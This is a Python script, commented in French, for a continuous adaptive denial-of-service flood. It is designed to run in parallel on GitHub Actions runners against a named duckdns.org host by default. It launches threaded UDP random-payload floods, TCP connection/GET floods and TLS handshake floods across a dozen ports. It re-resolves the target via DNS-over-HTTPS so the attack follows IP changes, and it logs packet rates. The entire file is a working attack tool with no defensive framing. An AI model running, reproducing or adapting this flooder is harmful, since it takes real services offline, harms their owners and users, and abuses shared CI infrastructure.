#!/usr/bin/env python3
"""
Flood continu adaptatif pour GitHub Actions.
- Résout le domaine via DNS-over-HTTPS, bascule auto sur la nouvelle IP si elle change.
- Shardé par variable SHARD/SHARDS (une instance par runner de la matrice).
- Sort proprement après MAX_RUNTIME (le workflow a un timeout juste au-dessus).
"""

import json
import os
import random
import socket
import ssl
import struct
import sys
import threading
import time
import urllib.request

# ------------------------- CONFIG -------------------------
DOMAIN = os.environ.get("TARGET", "alberto4512.duckdns.org")
SHARD = int(os.environ.get("SHARD", "0"))
SHARDS = max(1, int(os.environ.get("SHARDS", "1")))
MAX_RUNTIME = int(os.environ.get("MAX_RUNTIME", "19500"))   # 5h25
REFRESH = int(os.environ.get("REFRESH", "30"))             # re-check DNS
SIZE = int(os.environ.get("SIZE", "1400"))
# ----------------------------------------------------------

PORTS = [80, 443, 8080, 8443, 9000, 7547, 8000, 8888, 53, 3306, 8008, 4443]
TLS_PORTS = {443, 8443, 4443}
DOH = ("https://cloudflare-dns.com/dns-query", "https://dns.google/resolve")

STOP = threading.Event()
_lock = threading.Lock()
_slock = threading.Lock()
_ip = {"v": None}
_stats = {"udp": 0, "tcp": 0, "tls": 0}

TLS_CTX = ssl._create_unverified_context()


def get_ip():
    return _ip["v"]


def set_ip(v):
    with _lock:
        _ip["v"] = v


def bump(k, n=1):
    with _slock:
        _stats[k] = _stats.get(k, 0) + n


# ------------------------- DNS -------------------------

def _doh(url):
    req = urllib.request.Request(
        "%s?name=%s&type=A" % (url, DOMAIN),
        headers={"accept": "application/dns-json"})
    with urllib.request.urlopen(req, timeout=6) as r:
        data = json.loads(r.read().decode())
    return [a["data"] for a in data.get("Answer", []) if a.get("type") == 1]


def resolve():
    for _ in range(8):
        for url in DOH:
            try:
                ips = _doh(url)
                if ips:
                    return random.choice(ips)
            except Exception:
                pass
        try:
            infos = socket.getaddrinfo(DOMAIN, None, socket.AF_INET, socket.SOCK_STREAM)
            ips = sorted({x[4][0] for x in infos})
            if ips:
                return random.choice(ips)
        except Exception:
            pass
        time.sleep(2)
    return None


def watchdog():
    while not STOP.is_set():
        if STOP.wait(REFRESH):
            break
        new = resolve()
        if new and new != get_ip():
            print("[*] IP %s -> %s" % (get_ip(), new), flush=True)
            set_ip(new)


# ----------------------- VECTEURS -----------------------

def udp_worker(port):
    blob = os.urandom(SIZE)
    while not STOP.is_set():
        ip = get_ip()
        if not ip:
            time.sleep(0.2)
            continue
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        try:
            for _ in range(200):
                if STOP.is_set() or get_ip() != ip:
                    break
                try:
                    s.sendto(blob, (ip, port))
                    bump("udp")
                except OSError:
                    time.sleep(0.005)
        finally:
            s.close()


def _tcp():
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_LINGER, struct.pack("ii", 1, 0))
    s.settimeout(2.5)
    return s


def tcp_worker(port):
    req = b"GET / HTTP/1.1\r\nHost: x\r\nConnection: keep-alive\r\n\r\n"
    while not STOP.is_set():
        ip = get_ip()
        if not ip:
            time.sleep(0.2)
            continue
        s = _tcp()
        try:
            s.connect((ip, port))
            try:
                s.send(req)
            except OSError:
                pass
            bump("tcp")
        except OSError:
            pass
        finally:
            try:
                s.close()
            except OSError:
                pass


def tls_worker(port):
    while not STOP.is_set():
        ip = get_ip()
        if not ip:
            time.sleep(0.2)
            continue
        s = None
        try:
            s = TLS_CTX.wrap_socket(socket.socket(socket.AF_INET, socket.SOCK_STREAM),
                                    server_hostname=ip)
            s.settimeout(4)
            s.connect((ip, port))
            bump("tls")
        except Exception:
            pass
        finally:
            if s:
                try:
                    s.close()
                except OSError:
                    pass


# ------------------------- MAIN -------------------------

def main():
    ip = resolve()
    if not ip:
        print("[x] DNS KO pour %s" % DOMAIN, flush=True)
        sys.exit(1)
    set_ip(ip)

    ports = PORTS[SHARD::SHARDS] or PORTS
    print("[*] shard %d/%d cible %s -> %s ports %s"
          % (SHARD, SHARDS, DOMAIN, ip, ports), flush=True)

    threads = []
    for p in ports:
        for _ in range(8):
            threads.append(threading.Thread(target=udp_worker, args=(p,), daemon=True))
        for _ in range(8):
            threads.append(threading.Thread(target=tcp_worker, args=(p,), daemon=True))
        if p in TLS_PORTS:
            for _ in range(4):
                threads.append(threading.Thread(target=tls_worker, args=(p,), daemon=True))

    for t in threads:
        t.start()
    threading.Thread(target=watchdog, daemon=True).start()

    start = time.time()
    last = 0
    while not STOP.is_set():
        if STOP.wait(15):
            break
        el = time.time() - start
        with _slock:
            snap = dict(_stats)
        tot = sum(snap.values())
        print("%5.0fs ip=%s pps=%.0f %s"
              % (el, get_ip(), (tot - last) / 15.0,
                 " ".join("%s:%d" % kv for kv in snap.items())), flush=True)
        last = tot
        if el >= MAX_RUNTIME:
            print("[*] durée atteinte, sortie propre.", flush=True)
            break

    STOP.set()
    el = max(time.time() - start, 1)
    tot = sum(_stats.values())
    print("[+] fin: %d paquets en %.0fs (%.0f/s)" % (tot, el, tot / el), flush=True)


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        STOP.set()
